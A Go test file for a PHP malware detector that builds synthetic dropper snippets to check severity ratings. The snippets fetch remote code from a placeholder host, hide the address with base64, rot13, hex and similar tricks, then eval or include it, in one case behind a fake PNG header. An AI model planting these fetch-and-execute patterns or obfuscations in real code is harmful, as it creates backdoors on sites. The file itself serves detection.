package checks

import (
	"context"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/phptaint"
)

// taintShape is one way to supply the fetched address: statements to run
// first, and the expression that yields it.
type taintShape struct{ name, setup, address string }

const shapeURL = "http://example.invalid/p"

var resolvedShapes = []taintShape{
	{"literal", "", "'URL'"},
	{"variable", "$u='URL';", "$u"},
	{"two variables", "$a='URL'; $u=$a;", "$u"},
	{"split scheme", "$a='ht'; $b='tp://example.invalid/p';", "$a.$b"},
	{"constant", "const U='URL';", "U"},
	{"defined constant", "define('U','URL');", "U"},
	{"class constant", "class A{const U='URL';}", "A::U"},
	{"array", "$c=['u'=>'URL'];", "$c['u']"},
	{"branch", "", "($x?'URL':'http://example.invalid/q')"},
	{"heredoc", "$u=<<<X\nURL\nX;\n", "$u"},
	{"interpolated host", "$h='example.invalid';", `"http://$h/p"`},
	{"interpolated scheme", "$s='http';", `"$s://example.invalid/p"`},
	{"request", "", "$_GET['u']"},
	{"append", "$u='ht'; $u.='tp://example.invalid/p';", "$u"},
	{"escapes", "", `"\x68\164\u{74}p://example.invalid/p"`},
	{"base64", "", "base64_decode('aHR0cDovL2V4YW1wbGUuaW52YWxpZC9w')"},
	{"rot13", "", "str_rot13('uggc://rknzcyr.vainyvq/c')"},
	{"strrev", "", "strrev('p/dilavni.elpmaxe//:ptth')"},
	{"hex2bin", "", "hex2bin('687474703a2f2f6578616d706c652e696e76616c69642f70')"},
	{"chr", "", "chr(104).chr(116).chr(116).chr(112).'://example.invalid/p'"},
	{"implode", "", "implode('',['ht','tp://example.invalid/p'])"},
	{"str_replace", "", "str_replace('#','','h#t#t#p://example.invalid/p')"},
}

// These stay Low. They are limits of the analyzer, not benign code.
var unresolvedShapes = []taintShape{
	{"property", "class A{public $u='URL';} $o=new A;", "$o->u"},
	{"sprintf", "", "sprintf('%s://example.invalid/p','http')"},
	{"external data", "", "get_option('x')"},
}

// taintFlows are the ways the fetched text reaches execution. SETUP and
// ADDRESS are filled in from a shape.
var taintFlows = []struct{ name, source string }{
	{"inside eval", "SETUP eval(file_get_contents(ADDRESS));"},
	{"through a variable", "SETUP $r=file_get_contents(ADDRESS); eval($r);"},
	{"through a stream", "SETUP $f=fopen(ADDRESS,'r'); eval(stream_get_contents($f));"},
	{"written and included", "SETUP file_put_contents('/tmp/a.php',file_get_contents(ADDRESS)); include '/tmp/a.php';"},
	{"function", "SETUP function g($p){return file_get_contents($p);} eval(g(ADDRESS));"},
	{"method", "SETUP class G{function g($p){return file_get_contents($p);}} $g=new G; eval($g->g(ADDRESS));"},
	{"static method", "SETUP class G{static function g($p){return file_get_contents($p);}} eval(G::g(ADDRESS));"},
	{"named argument", "SETUP function g($q,$p){return file_get_contents($p);} eval(g(p:ADDRESS,q:1));"},
}

func shapeSource(flow string, s taintShape) []byte {
	src := strings.NewReplacer("SETUP", s.setup, "ADDRESS", s.address).Replace(flow)
	return []byte("<?php " + strings.ReplaceAll(src, "URL", shapeURL))
}

func noYARA() phpTaintJudgment { return (&yaraSnapshot{}).judge(context.Background()) }

// A dropper with a readable address must not depend on YARA. An address
// the analyzer cannot read stays a Warning while YARA cannot judge it.
func TestPHPTaintDropperShapesWithoutYARA(t *testing.T) {
	for _, flow := range taintFlows {
		for want, shapes := range map[alert.Severity][]taintShape{alert.High: resolvedShapes, alert.Warning: unresolvedShapes} {
			for _, s := range shapes {
				got := decidePHPTaint(phptaint.Analyze(context.Background(), shapeSource(flow.source, s)), noYARA)
				if !got.reported || got.severity != want {
					t.Errorf("%s, %s: got %+v, want %s", s.name, flow.name, got, want)
				}
			}
		}
	}
}

// The two droppers seen in production, rebuilt without their content: an
// include backdoor behind an image header, and a loader that caches its payload.
func TestPHPTaintProductionShapesWithoutYARA(t *testing.T) {
	for name, src := range map[string]string{
		"image header": "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR<?php $c=@file_get_contents('" + shapeURL + "'); $t=tempnam('/tmp','x'); file_put_contents($t,$c); include $t; ?>",
		"core named":   "<?php\n/**\n * Front to the application.\n */\n$u='" + shapeURL + "'; $c=file_get_contents($u); if ($c) { eval('?>'.$c); }",
	} {
		got := decidePHPTaint(phptaint.Analyze(context.Background(), []byte(src)), noYARA)
		if !got.reported || got.severity < alert.High {
			t.Errorf("%s: got %+v", name, got)
		}
	}
}
